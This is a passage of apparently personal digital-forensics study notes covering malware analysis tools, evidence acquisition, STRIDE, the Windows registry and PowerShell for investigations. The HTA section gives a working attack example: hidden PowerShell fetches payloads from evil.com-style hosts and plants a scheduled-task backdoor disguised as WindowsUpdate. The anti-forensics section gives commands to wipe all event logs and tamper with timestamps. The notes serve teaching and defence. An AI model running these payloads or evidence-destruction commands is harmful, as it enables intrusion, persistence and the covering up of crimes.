4. **DNS:** Cache poisoning, rogue DNS servers

---

## 🦠 Malware Analysis

### 🔍 Static Analysis (Structure-based)

**Definition:** Examining malware without executing it, analyzing code structure, strings, and metadata.

Examines source code, API calls, libraries without execution.

**Ghidra:**
- **Developer:** NSA (released as open source)
- **Purpose:** Reverse engineering framework
- **Features:** Disassembler, decompiler, debugger, scripting engine
- **Supported Formats:** PE, ELF, Mach-O, and many others
- **Use Case:** Understanding malware functionality, finding vulnerabilities

**IDA Pro:**
- **Type:** Commercial disassembler
- **Strengths:** Industry standard, extensive plugin ecosystem
- **Features:** Advanced debugging, graph visualization
- **Cost:** Expensive but powerful

**OllyDbg:**
- **Type:** 32-bit Windows debugger
- **Strengths:** User-friendly interface, plugin support
- **Analysis:** Assembly code inspection, breakpoint setting
- **Limitation:** Only 32-bit applications
- **Best For:** Beginner reverse engineers, Windows malware

**x64dbg:**
- **Evolution:** Modern successor to OllyDbg
- **Support:** Both 32-bit and 64-bit applications
- **Features:** Advanced debugging, scripting, plugin architecture
- **Interface:** Similar to OllyDbg but with modern enhancements

**Static Analysis Process:**
1. **File Information:** Type, size, creation date, digital signatures
2. **String Analysis:** Embedded URLs, file paths, error messages
3. **Import Analysis:** Windows APIs used, system functions called
4. **Disassembly:** Converting machine code to assembly language
5. **Code Flow:** Understanding program logic and functionality

### ⚙️ Dynamic Analysis (Behavior-based)

**Definition:** Executing malware in controlled environment to observe behavior.

Observes malware execution in controlled environment.

**Cuckoo Sandbox:**
- **Type:** Automated malware analysis system
- **Environment:** Isolated virtual machines
- **Monitoring:** API calls, network traffic, file system changes
- **Reports:** Detailed behavioral analysis, IoCs (Indicators of Compromise)

**Any.run:**
- **Platform:** Cloud-based interactive sandbox
- **Features:** Real-time analysis, network monitoring, MITRE ATT&CK mapping
- **Advantage:** No local infrastructure required
- **Use Case:** Quick malware analysis, threat hunting

**OllyDbg:**
- **Use Case:** Manual dynamic analysis debugger

**Dynamic Analysis Observations:**
- **Network Behavior:** DNS queries, HTTP requests, C2 communication
- **File System:** Created, modified, or deleted files
- **Registry:** Changes to Windows registry keys
- **Process Activity:** Child processes, memory usage, API calls

### 📄 Document-Based Malware Analysis

**Macro Malware:**
- Runs behind any Microsoft document file
- Embedded in Office documents (Word, Excel, PowerPoint)
- Uses VBA (Visual Basic for Applications) macros
- Auto-executes on document open (if macros enabled)
- Common delivery vector for ransomware and trojans

**Tools:**
* **oletools** – Analyze Microsoft Office documents
* **pdfid** – Identify suspicious PDF elements
* **pdf-parser** – Extract PDF objects and streams

### 💥 HTA (HTML Application) Attacks

**What is HTA?**
HTML Application files (.hta) that run with full trust in Windows, allowing execution of arbitrary code through Internet Explorer engine.

**Attack Vector:**
- **Delivery:** Email attachments, malicious downloads, drive-by downloads
- **Execution:** Double-clicking .hta file runs code with user privileges
- **Evasion:** Appears as web content but executes as application

**Example HTA Attack:**
```html
<html>
<head>
<title>System Update</title>
</head>
<body>
<h2>Installing Critical Security Update...</h2>
<script language="VBScript">
  ' Create shell object
  Set shell = CreateObject("WScript.Shell")
  
  ' Download and execute payload
  shell.run "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command ""IEX(New-Object Net.WebClient).downloadString('http://malicious-server.com/payload.ps1')"""
  
  ' Close HTA window
  window.close()
</script>
</body>
</html>
```

**PowerShell Payload (payload.ps1):**
```powershell
# Download second stage
$client = New-Object Net.WebClient
$client.Headers.Add("User-Agent", "Mozilla/5.0")
$payload = $client.DownloadString("http://evil.com/stage2.ps1")

# Execute in memory
Invoke-Expression $payload

# Establish persistence
$trigger = New-ScheduledTaskTrigger -AtLogOn
$action = New-ScheduledTaskAction -Execute "powershell" -Argument "-WindowStyle Hidden -File C:\temp\backdoor.ps1"
Register-ScheduledTask -TaskName "WindowsUpdate" -Trigger $trigger -Action $action
```

**MITRE ATT&CK Mapping:**
- **T1218.005:** System Binary Proxy Execution: Mshta
- **T1059.001:** Command and Scripting Interpreter: PowerShell
- **T1053.005:** Scheduled Task/Job: Scheduled Task

### 🔑 Key Analysis Concepts

**Debugger vs Decompiler:**
* **Debugger** – Dynamic analysis tool that allows you to control and observe program execution in real-time (OllyDbg, x64dbg)
* **Decompiler** – Static analysis tool that converts compiled machine code (binary) back into higher-level programming language like C, C++, Java (Ghidra, IDA Pro)

**Key Artifacts:**
- Registry modifications
- File system changes
- Network indicators
- Process injection techniques
- Persistence mechanisms

---

## 💾 Data Acquisition

### **Acquisition Types:**

**Physical vs Digital Data Acquisition:**

**📂 Logical Acquisition:**
- **Definition:** Copying files and folders that are accessible by the operating system
- **Speed:** Faster than physical acquisition
- **Data Retrieved:** Active files, allocated disk space only
- **Use Cases:** Quick analysis, specific file recovery, live systems
- **Limitations:** Doesn't capture deleted files, slack space, or unallocated areas
- **Tools:** FTK Imager (logical), Autopsy, X-Ways Forensics
- **Example:** Copying Documents folder from a running Windows system

**💽 Physical Acquisition:**
- **Definition:** Bit-by-bit copy of entire storage device
- **Coverage:** All data including deleted files, slack space, unallocated areas
- **Time:** Slower due to complete device imaging
- **Forensic Value:** Higher - can recover more evidence
- **Use Cases:** Comprehensive investigations, court cases, suspected data hiding
- **Process:** Creates exact duplicate (forensic image) with cryptographic hash verification

**Acquisition Comparison:**
| Aspect | Logical | Physical |
|--------|---------|----------|
| **Speed** | Fast (minutes-hours) | Slow (hours-days) |
| **Data Coverage** | Active files only | Complete device |
| **Deleted Files** | ❌ No | ✅ Yes |
| **File Metadata** | ✅ Yes | ✅ Yes |
| **Slack Space** | ❌ No | ✅ Yes |
| **Legal Admissibility** | Limited | High |

### 🛠️ Creating Forensic Images

**Methods to create device images:**
1. **FTK Imager** – GUI-based imaging tool
2. **dd command** – `dd if=/dev/sda of=image.raw bs=4M`
3. **Autopsy** – Built-in imaging capabilities
4. **Guymager** – Linux GUI imaging
5. **Mobile-specific tools** – Cellebrite, Oxygen Forensics

### 📦 Faraday Bag

**What is a Faraday Bag?**
- **Purpose:** Electromagnetic shielding container that blocks all wireless signals
- **Material:** Conductive fabric or metal mesh lining
- **Blocking Capability:** Wi-Fi, Bluetooth, cellular, GPS, RFID, NFC signals
- **Size Range:** Phone pouches to laptop bags to room-sized enclosures

**Why Use in Digital Forensics?**
- **Prevent Remote Wiping:** Stops suspects from remotely deleting evidence
- **Block Automatic Updates:** Prevents OS/app updates that might overwrite evidence
- **Preserve Network State:** Maintains current network configurations
- **Chain of Custody:** Ensures device state doesn't change during transport

**Usage Scenarios:**
1. **Mobile Device Seizure:** Immediate placement in Faraday bag after power-off
2. **IoT Device Collection:** Isolating smart home devices, fitness trackers
3. **Vehicle Forensics:** Blocking telematics and GPS communication
4. **Corporate Investigations:** Securing devices during internal investigations

**Testing Faraday Effectiveness:**
```bash
# Before placing device in bag
ping google.com  # Should work normally

# After placing in bag
ping google.com  # Should timeout/fail
# Try calling the phone - should go straight to voicemail
# Test Wi-Fi connectivity - should show no networks
```

---

## 🔄 Forensic Lifecycle

### **5-Phase Digital Forensics Process:**

**1. 🔍 Identification**
- **Definition:** Recognizing potential digital evidence and its locations
- **Activities:**
  - Scene assessment and documentation
  - Evidence identification and cataloging
  - Determining acquisition priorities
  - Risk assessment for evidence preservation
- **Example:** Identifying suspect's laptop, smartphone, USB drives, and cloud accounts at crime scene

**2. 📦 Collection/Preservation**
- **Definition:** Securing and preserving digital evidence without alteration
- **Activities:**
  - Photographing evidence in original state
  - Proper packaging and labeling
  - Chain of custody documentation
  - Creating forensic images with hash verification
- **Example:** Creating bit-for-bit copy of hard drive using write-blocker

**3. 🧪 Analysis/Examination**
- **Definition:** Processing and examining evidence to extract relevant information
- **Activities:**
  - Recovering deleted files
  - Timeline analysis
  - Keyword searching
  - Malware detection and analysis
  - Data correlation and pattern recognition
- **Example:** Analyzing browser history, email communications, and file timestamps

**4. 📝 Documentation/Reporting**
- **Definition:** Recording findings, methods, and conclusions in detailed report
- **Activities:**
  - Technical methodology documentation
  - Evidence inventory and analysis results
  - Timeline of events reconstruction
  - Expert conclusions and opinions
- **Example:** 50-page forensic report detailing evidence of intellectual property theft

**5. 🗄️ Preservation/Archival**
- **Definition:** Long-term storage of evidence and case materials
- **Activities:**
  - Secure evidence storage
  - Backup creation and verification
  - Access control and logging
  - Retention policy compliance
- **Example:** Storing forensic images in climate-controlled evidence room for 7+ years

---

## 🚨 STRIDE Framework

**What is STRIDE?**
STRIDE is a threat modeling framework developed by Microsoft to categorize security threats and guide mitigation strategies.

### **Detailed Threat Categories:**

**S - Spoofing Identity**
- **Definition:** Pretending to be someone or something else
- **Examples:**
  - Email spoofing (forging sender address)
  - IP address spoofing in network attacks
  - User impersonation through stolen credentials
- **Impact:** Unauthorized access, reputation damage, fraud
- **Mitigation:** Strong authentication (MFA), digital signatures, certificate validation

**T - Tampering with Data**
- **Definition:** Malicious modification of data in transit or at rest
- **Examples:**
  - SQL injection altering database records
  - Man-in-the-middle attacks modifying network traffic
  - Malware corrupting system files
- **Impact:** Data integrity loss, system compromise, financial fraud
- **Mitigation:** Cryptographic hashes, digital signatures, access controls, input validation

**R - Repudiation**
- **Definition:** Denying performance of an action without proof
- **Examples:**
  - User claiming they didn't send an email
  - Denying financial transaction completion
  - Claiming unauthorized system access
- **Impact:** Legal disputes, accountability issues, fraud
- **Mitigation:** Audit logs, digital signatures, non-repudiation protocols, video surveillance

**I - Information Disclosure**
- **Definition:** Exposing information to unauthorized individuals
- **Examples:**
  - Data breaches exposing customer records
  - Insider threats sharing confidential documents
  - Misconfigured cloud storage buckets
- **Impact:** Privacy violations, competitive disadvantage, regulatory fines
- **Mitigation:** Encryption, access controls, data classification, privacy policies

**D - Denial of Service**
- **Definition:** Denying or degrading service to legitimate users
- **Examples:**
  - DDoS attacks overwhelming web servers
  - Resource exhaustion through malicious requests
  - Physical destruction of critical infrastructure
- **Impact:** Business disruption, revenue loss, customer dissatisfaction
- **Mitigation:** Load balancing, rate limiting, redundancy, DDoS protection services

**E - Elevation of Privilege**
- **Definition:** Gaining higher access rights than authorized
- **Examples:**
  - Buffer overflow exploits gaining admin rights
  - Social engineering to obtain administrative credentials
  - Malware escalating from user to system level
- **Impact:** Complete system compromise, data theft, persistent access
- **Mitigation:** Principle of least privilege, regular patching, security monitoring, privilege access management

**STRIDE Application Example:**
```
Web Application Threat Model:
=============================
Asset: Customer Database

S - Attacker spoofs admin login page
T - SQL injection modifies customer records  
R - Admin denies making unauthorized changes
I - Database backup exposed in cloud storage
D - DDoS attack makes website unavailable
E - Web shell uploaded to gain server access

Mitigations:
- SSL certificates and HTTPS enforcement (S)
- Parameterized queries and input validation (T)
- Database audit logs and digital signing (R)
- Encryption and access controls for backups (I)
- DDoS protection and rate limiting (D)
- Web application firewall and security scanning (E)
```

---

## 🧰 Essential Tools List

### **Comprehensive Forensics Toolkit:**

| Tool | Purpose | Platform | Cost | Best Use Case |
|------|---------|----------|------|---------------|
| Autopsy | Digital forensics platform | Cross-platform | Free | Complete case analysis |
| FTK Imager | Evidence imaging | Windows | Free | Forensic imaging |
| Ghidra | Reverse engineering | Cross-platform | Free | Malware analysis |
| Velociraptor | Endpoint monitoring | Cross-platform | Free | Live forensics |
| Volatility 3 | RAM dump analysis | Cross-platform | Free | Memory forensics |
| EXIFtool | Metadata extraction | Cross-platform | Free | Image forensics |
| Andriller | Android forensics | Cross-platform | Free | Mobile device analysis |
| Belkasoft | Mobile/computer forensics | Windows | Paid | Multi-platform investigations |
| Magnet AXIOM | Digital investigation | Windows | Paid | Comprehensive analysis |
| Cellebrite UFED | Mobile extraction | Windows | Paid | Professional mobile forensics |
| Oxygen Forensics | Mobile forensics | Windows | Paid | Mobile and cloud analysis |

---

## 🖥️ Windows Security & Authentication

### 🔐 Active Directory (AD)

**What is Active Directory?**
- Centralized authentication and authorization service
- Manages users, computers, and resources in Windows networks
- Directory service for Windows domain networks

**Domain:**
- Logical grouping of network objects (e.g., pcapworkshop.net)
- Created in internal AD infrastructure
- Central authentication point

**Domain Controller:**
- Server managing AD domain
- Authenticates users and computers
- Stores user credentials and policies
- Handles permission changes across domain

**Admin Operations:**
- Login as admin directly, OR
- Use domain controller for centralized management
- Privilege escalation monitoring critical

### 🎫 Authentication Protocols

**Kerberos (KRB5)**
- Primary network authentication protocol
- Ticket-based authentication system
- Default in Active Directory environments

**Wireshark Analysis:**
```
Filter: kerberos.CNameString
Purpose: Check network login attempts
Protocol: KRB5
```

### **Windows User Management:**

```cmd
# List all user accounts
net user

# Display detailed user information
net user username

# Create new user account
net user newuser password123! /add

# Add user to administrators group
net localgroup administrators newuser /add

# Reset user password
net user username newpassword123!

# Disable user account
net user username /active:no

# Enable user account
net user username /active:yes

# Set password expiration
net user username /expires:12/31/2024
```

### **Network Connection Analysis:**

```cmd
# Show all network connections with process IDs
netstat -ano

# Show only TCP connections
netstat -an -p tcp

# Show connections with process names
netstat -anb

# Continuous monitoring (refresh every 5 seconds)
netstat -an 5

# Show routing table
route print

# Display ARP table
arp -a
```

### **Security Analysis Commands:**

```powershell
# Get system information
Get-ComputerInfo

# List running processes with details
Get-Process | Select-Object Name, Id, CPU, WorkingSet

# Check Windows services
Get-Service | Where-Object {$_.Status -eq "Running"}

# Review installed programs
Get-WmiObject -Class Win32_Product | Select-Object Name, Version

# Audit user login events
Get-EventLog -LogName Security -InstanceId 4624 -Newest 10

# Check scheduled tasks
Get-ScheduledTask | Where-Object {$_.State -eq "Running"}
```

### **🔍 Forensic Indicators to Monitor:**

**Suspicious Network Connections:**
- Unknown outbound TCP connections on unusual ports
- Connections to foreign IP addresses
- Persistent connections during off-hours
- High data volume transfers

**Example Analysis:**
```cmd
C:\> netstat -ano | findstr :4444
TCP    192.168.1.100:4444     203.0.113.50:80      ESTABLISHED    1234

# Process ID 1234 connecting to external server on port 4444
# Investigate process: tasklist /fi "PID eq 1234"
```

### 📊 Critical Event IDs

📄 [[Windows Event IDs Reference](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/appendix-l--events-to-monitor)](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/appendix-l--events-to-monitor)

**Key Event IDs:**
- **4624** – Successful logon
- **4625** – Failed logon
- **4648** – Logon using explicit credentials
- **4672** – Special privileges assigned
- **4688** – Process creation
- **4698** – Scheduled task created
- **4724** – Password reset attempt
- **4732** – User added to security group
- **1102** – Audit log cleared (red flag!)
- **7045** – Service installed

---

## 🕵️ Anti-Forensics Techniques

📄 [[Anti Forensics Github](https://github.com/MikeHorn-git/WAFS?tab=readme-ov-file)](https://github.com/MikeHorn-git/WAFS?tab=readme-ov-file)

### **What are Anti-Forensics?**
Anti-forensics refers to attempts to negatively affect the existence, amount, and/or quality of evidence from a crime scene, or make the analysis and examination of evidence difficult or impossible to conduct.

### **Common Anti-Forensics Methods:**

**🗑️ Log Deletion**
- **Purpose:** Remove evidence of malicious activities
- **Techniques:**
  - Clearing Windows Event Logs
  - Deleting web browser history
  - Removing application logs
  - Overwriting log files with benign entries

**Example Commands:**
```cmd
# Clear all event logs (requires admin privileges)
for /f "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"

# Clear specific logs
wevtutil cl System
wevtutil cl Security
wevtutil cl Application

# Delete browser history
del /q "%USERPROFILE%\AppData\Local\Google\Chrome\User Data\Default\History"
```

**🧹 Secure Wiping**
- **Purpose:** Permanently delete files beyond recovery
- **Methods:**
  - Multiple overwrites with random data
  - DoD 5220.22-M standard (3-pass overwrite)
  - Gutmann method (35-pass overwrite)
  - SSD secure erase commands

**Popular Tools:**
- DBAN (Darik's Boot and Nuke)
- CCleaner secure deletion
- SDelete (Microsoft Sysinternals)
- Eraser

**⏳ Timestamp Tampering**
- **Purpose:** Alter file creation, modification, and access times
- **Impact:** Disrupts timeline analysis in forensic investigations
- **Methods:**
  - Using timestomp (Metasploit framework)
  - PowerShell commands to modify timestamps
  - Touch command in Linux/Unix systems
  - Specialized timestamp manipulation tools

**Example Timestamp Manipulation:**
```powershell
# PowerShell timestamp modification
$file = "C:\evidence\document.txt"
$(Get-Item $file).CreationTime = "01/01/2020 12:00:00"
$(Get-Item $file).LastWriteTime = "01/01/2020 12:00:00"
$(Get-Item $file).LastAccessTime = "01/01/2020 12:00:00"

# Using timestomp (Metasploit)
timestomp -z "03/17/2004 14:00:25" C:\evidence\document.txt
```

**🛡️ Encryption & Steganography**
- **File Encryption:** AES, RSA encryption to hide file contents
- **Full Disk Encryption:** BitLocker, VeraCrypt, FileVault
- **Steganography:** Hiding data within images, audio, or video files
- **Network Encryption:** VPNs, Tor network, encrypted messaging

---

## 📧 Email Headers

### **What are Email Headers?**
Email headers contain metadata about the email's journey from sender to recipient, including routing information, authentication details, and technical parameters.

### **Key Header Fields for Forensic Analysis:**

**Essential Headers:**
```
From: sender@example.com
To: recipient@company.com  
Subject: Quarterly Report
Date: Mon, 15 Jan 2024 14:30:00 +0000
Message-ID: <abc123def456@mail.example.com>
```

**Routing Headers:**
```
Received: from mail.example.com (mail.example.com [203.0.113.50])
    by mx.company.com with ESMTP id 12345
    Mon, 15 Jan 2024 14:30:15 +0000
Received: from [192.168.1.100] (client.isp.com [198.51.100.25])
    by mail.example.com with ESMTP
    Mon, 15 Jan 2024 14:29:58 +0000
```

**Authentication Headers:**
```
Authentication-Results: company.com;
    spf=pass smtp.mailfrom=example.com;
    dkim=pass header.d=example.com;
    dmarc=pass header.from=example.com
X-Originating-IP: 192.168.1.100
X-Mailer: Microsoft Outlook 16.0
```

### **🔍 Forensic Analysis Techniques:**

**Received Header Analysis:**
- **Reading Order:** Bottom to top (chronological order)
- **IP Tracing:** Track email's path through servers
- **Time Analysis:** Identify delays or suspicious routing
- **Geolocation:** Map IP addresses to physical locations

**Spoofing Detection:**
```
# Legitimate email path
Received: from outlook.office365.com → company.com (VALID)

# Suspicious email path  
From: security@microsoft.com
Received: from suspicious-server.ru → company.com (SPOOFED)
```

**Authentication Verification:**
- **SPF (Sender Policy Framework):** Verifies sending server authorization
- **DKIM (DomainKeys Identified Mail):** Cryptographic signature verification  
- **DMARC (Domain-based Message Authentication):** Policy enforcement for SPF/DKIM failures

---

## 💾 Linux File Systems

### **What is Linux?**
Linux is actually a **kernel** (the core component that manages system resources), not a complete operating system. What most people call "Linux" is actually a Linux distribution that combines the Linux kernel with GNU tools, utilities, and applications.

**Linux Distribution Components:**
- **Linux Kernel:** Core system management (process, memory, hardware)
- **GNU Tools:** Command-line utilities (ls, cp, mv, grep, etc.)
- **Desktop Environment:** GUI (GNOME, KDE, XFCE)
- **Package Manager:** Software installation (apt, yum, pacman)
- **Applications:** User programs and services

### **File System Types Supported:**

**ext4 (Fourth Extended File System)**
- **Current Standard:** Default on most Linux distributions
- **Features:** Journaling, large file support (16TB), backward compatibility
- **Max Volume Size:** 1 exabyte
- **Forensic Value:** Journal contains metadata about file operations

**ext3/ext2**
- **Legacy Systems:** Older extended file systems
- **ext2:** No journaling, simple structure
- **ext3:** Added journaling to ext2
- **Forensic Note:** ext2 easier to recover deleted files (no journaling overwrites)

**XFS**
- **Purpose:** High-performance journaling file system
- **Strengths:** Large files, parallel I/O, online defragmentation
- **Use Cases:** Enterprise servers, databases, high-performance computing
- **Forensic Challenge:** Complex metadata structure

**Btrfs (B-Tree File System)**
- **Modern Features:** Copy-on-write, snapshots, checksumming
- **Advantages:** Data integrity, compression, RAID support
- **Forensic Value:** Snapshots preserve historical file states
- **Status:** Still evolving, not yet default on major distributions

**NTFS Support**
- **Purpose:** Reading/writing Windows NTFS partitions
- **Tool:** ntfs-3g driver
- **Use Cases:** Dual-boot systems, Windows file recovery
- **Forensic Application:** Cross-platform investigations

**FAT32/exFAT**
- **Compatibility:** Universal support across operating systems
- **Use Cases:** USB drives, SD cards, external storage
- **Limitations:** FAT32 has 4GB file size limit
- **Forensic Value:** Simple structure, good for deleted file recovery

### 📱 Mobile File Systems

**Android:**
- ext4 (userdata partition)
- F2FS (Flash-Friendly File System)
- YAFFS2 (older devices)

**iOS:**
- APFS (iOS 10.3+)
- HFS+ (older iOS versions)

**Mac:**
- APFS (current default since macOS High Sierra)
- HFS+ (legacy)
- Case-sensitive variants

### 🆚 NTFS vs FAT

| Feature | NTFS | FAT32 |
|---------|------|-------|
| Max file size | 16 EB (theoretical) | 4 GB |
| Permissions | Yes | No |
| Encryption | Yes (EFS) | No |
| Journaling | Yes | No |
| Use case | Modern Windows | USB drives, compatibility |

### **File System Forensic Commands:**
```bash
# List file systems and mount points
df -T

# Display file system type
fsck -N /dev/sda1

# Mount read-only for forensics
mount -o ro,loop /dev/sda1 /mnt/evidence

# Create forensic image
dd if=/dev/sda of=/evidence/disk_image.dd bs=512 conv=noerror,sync

# File system analysis
fsstat /dev/sda1          # Display file system details
fls /dev/sda1             # List files and directories
ils /dev/sda1             # List inodes
```

---

## 🗂️ Windows Registry & Forensics Artifacts

### **Windows Registry Structure:**

**What is the Windows Registry?**
The Windows Registry is a hierarchical database that stores configuration settings, user preferences, and system information for Windows operating systems.

**Main Registry Hives:**
```
HKEY_CLASSES_ROOT (HKCR)
├── File associations and COM objects
└── Links to HKLM\SOFTWARE\Classes

HKEY_CURRENT_USER (HKCU) 
├── Current user's preferences and settings
└── Links to specific user hive in HKEY_USERS

HKEY_LOCAL_MACHINE (HKLM)
├── SOFTWARE (system-wide applications)
├── SYSTEM (hardware and drivers)
├── HARDWARE (current hardware configuration)
├── SAM (Security Account Manager)
└── SECURITY (security policies)

HKEY_USERS (HKU)
├── All user profiles
├── .DEFAULT (default user template)
└── User SIDs (S-1-5-21-...)

HKEY_CURRENT_CONFIG (HKCC)
└── Current hardware profile (links to HKLM\SYSTEM)
```

### **📝 Prefetch Files (.pf files / .pa files)**

**What are Prefetch Files?**
Windows performance optimization feature that tracks application usage and speeds up program loading by pre-loading frequently used files.

**Location:** `C:\Windows\Prefetch\`

**Purpose:**
Used to open or execute files fast. Keeps a record of the data which was previously opened.

**File Naming Convention:**
```
NOTEPAD.EXE-D8414F97.pf
├── NOTEPAD.EXE (executable name)
├── D8414F97 (hash of executable path)
└── .pf (prefetch file extension)
```

**Forensic Information Available:**
- **Last Run Time:** When program was last executed
- **Run Count:** How many times program has been executed
- **Files Accessed:** Files and directories accessed during execution
- **Volume Serial Numbers:** Storage devices accessed

**Prefetch Analysis Tools:**
```bash
# Using PECmd (Eric Zimmerman's tool)
PECmd.exe -f "C:\Windows\Prefetch\NOTEPAD.EXE-D8414F97.pf"

# Bulk processing
PECmd.exe -d "C:\Windows\Prefetch" --csv "C:\Analysis\prefetch_results.csv"
```

**Example Prefetch Analysis:**
```
Executable: CHROME.EXE
Hash: A1B2C3D4
Last Run: 2024-01-15 14:30:25
Run Count: 847
Files Accessed: 2,341
Directories: 89
Volume Info: C:\ (Serial: 12AB-34CD), D:\ (Serial: 56EF-78GH)
```

**Limitations:**
- Only last 128 executions (Windows 7/8)
- Only last 1024 entries (Windows 10)
- Can be disabled by attackers

### **🗝️ Registry Keys & NTUSER.DAT**

**NTUSER.DAT Creation:**
- **When:** Created at user's first login to the system
- **Location:** `C:\Users\[Username]\NTUSER.DAT`
- **Purpose:** Stores user-specific registry settings (HKEY_CURRENT_USER)
- **Backup:** NTUSER.DAT.BAK created as backup copy

**Registry Files Location:**
```
User-specific:
C:\Users\[Username]\NTUSER.DAT (created at first login)

System-wide:
C:\Windows\System32\config\
├── SYSTEM
├── SOFTWARE
├── SAM
└── SECURITY
```

**Important Registry Locations for Forensics:**

**User Activity:**
```
HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs
├── Recently opened documents
└── MRU (Most Recently Used) lists

HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU  
├── Recent "Run" dialog entries
└── Commands executed by user
```

**Program Execution:**
```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Layers
├── Application compatibility settings
└── Programs requiring special execution modes

HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist
├── Program execution tracking (ROT13 encoded)
└── Statistical information about program usage
```

### **🗃️ ShellBags**

**What are ShellBags?**
Windows uses the Shellbag keys to store user preferences for GUI folder display within Windows Explorer.

**Forensic Significance:**
- **Folder Access History:** Shows folders user has accessed
- **Deleted Folder Evidence:** Retains information about deleted folders
- **Timeline Information:** When folders were first/last accessed
- **Network Locations:** Remote folders and shared drives accessed
- **Removable Media:** USB drives and external storage accessed

**ShellBag Registry Locations:**
```
Windows XP:
HKCU\Software\Microsoft\Windows\Shell\BagMRU
HKCU\Software\Microsoft\Windows\Shell\Bags

Windows 7+:
HKCU\Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\BagMRU
HKCU\Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\Bags
HKCU\Software\Microsoft\Windows\Shell\BagMRU
HKCU\Software\Microsoft\Windows\Shell\Bags
```

**ShellBag Analysis Example:**
```
Folder: C:\Users\John\Documents\Secret_Project
First Access: 2024-01-10 09:15:23
Last Access: 2024-01-15 16:42:17
View Settings: Details view, sorted by date
Status: Folder was deleted on 2024-01-16, but ShellBag entry remains

Forensic Value:
- Proves user accessed "Secret_Project" folder
- Shows folder existed and was actively used
- Timeline establishes user activity patterns
- Evidence persists even after folder deletion
```

**ShellBag Analysis Tools:**
- **ShellBags Explorer:** GUI tool by Eric Zimmerman
- **sbag:** Command-line ShellBag parser
- **Registry Explorer:** View raw registry data

### 🗑️ Orphan Files

**What are Orphan Files?**
Those files which don't have proper path or memory address. They give us the reflection of those files which were present previously.

**Forensic Significance:**
- Indicate deleted or hidden files
- Found in unallocated space
- Require disk image for recovery
- Help reconstruct deleted data

**Autopsy Limitations:**
- **Logical sources (.tar archives):** Autopsy treats them like folders of extracted files
  - No unallocated space in .tar — just structured container of existing files
  - Autopsy can't find orphan files — they aren't in the tar
  - "Picture Analyzer" and "Extension Mismatch Detector" modules still work
  - "Orphan Files" node will never appear for logical backups

**Bottom Line:**
To get orphan/deleted file recovery, you need a **disk image (.E01, .dd, etc.)** from the original system, NOT a .tar logical backup.

---

## 💻 CMD vs PowerShell

### **Fundamental Differences:**

| Feature | CMD (Command Prompt) | PowerShell |
|---------|---------------------|------------|
| **Architecture** | Simple command interpreter | Object-oriented shell and scripting language |
| **Data Handling** | Text-based output | .NET objects |
| **Scripting** | Batch files (.bat/.cmd) | Scripts (.ps1) and modules |
| **Pipe Behavior** | Passes text between commands | Passes objects between cmdlets |
| **Case Sensitivity** | Case-insensitive | Case-insensitive by default |
| **Error Handling** | Basic error levels | Comprehensive exception handling |
| **Remote Execution** | Limited (requires additional tools) | Built-in remoting capabilities |

### **CMD Examples:**
```cmd
REM Basic file operations
dir C:\Windows\System32
copy file1.txt file2.txt
move file1.txt C:\Temp\

REM Network commands
ipconfig /all
ping google.com
netstat -an

REM Process management
tasklist
taskkill /PID 1234
```

### **PowerShell Examples:**
```powershell
# Object-based operations
Get-Process | Where-Object {$_.CPU -gt 100} | Sort-Object CPU -Descending

# File operations with metadata
Get-ChildItem C:\Windows\System32 | Select-Object Name, Length, CreationTime

# Network operations
Get-NetTCPConnection | Where-Object {$_.State -eq "Established"}
Test-NetConnection -ComputerName google.com -Port 80
```

### **🔍 PowerShell in Windows Forensics:**

**Why PowerShell is Powerful for Forensics:**

**1. Object-Oriented Output:**
```powershell
# Instead of parsing text, work with objects
$processes = Get-Process
$processes[0] | Get-Member  # Shows all available properties and methods
```

**2. WMI (Windows Management Instrumentation) Access:**
```powershell
# System information
Get-WmiObject -Class Win32_ComputerSystem
Get-WmiObject -Class Win32_OperatingSystem

# Installed software
Get-WmiObject -Class Win32_Product | Select-Object Name, Version, InstallDate

# Running processes with command lines
Get-WmiObject -Class Win32_Process | Select-Object Name, CommandLine, CreationDate
```

**3. Registry Analysis:**
```powershell
# Navigate registry like file system
cd HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\

# Get registry values
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion"

# Search for specific registry keys
Get-ChildItem -Path HKCU:\Software -Recurse | Where-Object {$_.Name -match "Run"}
```

**4. Event Log Analysis:**
```powershell
# Get recent security events
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4624} -MaxEvents 100

# Search for specific events
Get-WinEvent -FilterHashtable @{LogName='System'; Level=2} | Select-Object TimeCreated, Id, LevelDisplayName, Message

# Export events to CSV
Get-WinEvent -LogName Security | Export-Csv -Path C:\Analysis\security_events.csv
```

**5. File System Forensics:**
```powershell
# Get file metadata
Get-ItemProperty -Path "C:\evidence\document.txt" | Select-Object *Time*

# Find files by criteria
Get-ChildItem -Path C:\ -Recurse -File | Where-Object {
    $_.Extension -eq ".exe" -and $_.CreationTime -gt "2024-01-01"
}

# Calculate file hashes
Get-FileHash -Path "C:\evidence\document.txt" -Algorithm SHA256
```

**6. Network Forensics:**
```powershell
# Active network connections with process info
Get-NetTCPConnection | Select-Object LocalAddress, LocalPort, RemoteAddress, RemotePort, State, @{
    Name="ProcessName"; Expression={(Get-Process -Id $_.OwningProcess).ProcessName}
}

# DNS resolution history (requires DNS Client PowerShell module)
Get-DnsClientCache | Select-Object Entry, Data, Type

# Network adapter information
Get-NetAdapter | Select-Object Name, InterfaceDescription, MacAddress, LinkSpeed
```

**7. Remote Forensics:**
```powershell
# Execute commands on remote computers
Invoke-Command -ComputerName REMOTE-PC -ScriptBlock {Get-Process}

# Copy files from remote systems
Copy-Item -Path "\\REMOTE-PC\C$\evidence\file.txt" -Destination "C:\Analysis\"

# Establish persistent session
$session = New-PSSession -ComputerName REMOTE-PC
Invoke-Command -Session $session -ScriptBlock {Get-EventLog -LogName Security -Newest 100}
```

---

## 📊 Windows Activity Monitoring

### **Comprehensive User Activity Tracking:**

**🎯 Key Artifacts Working Together:**

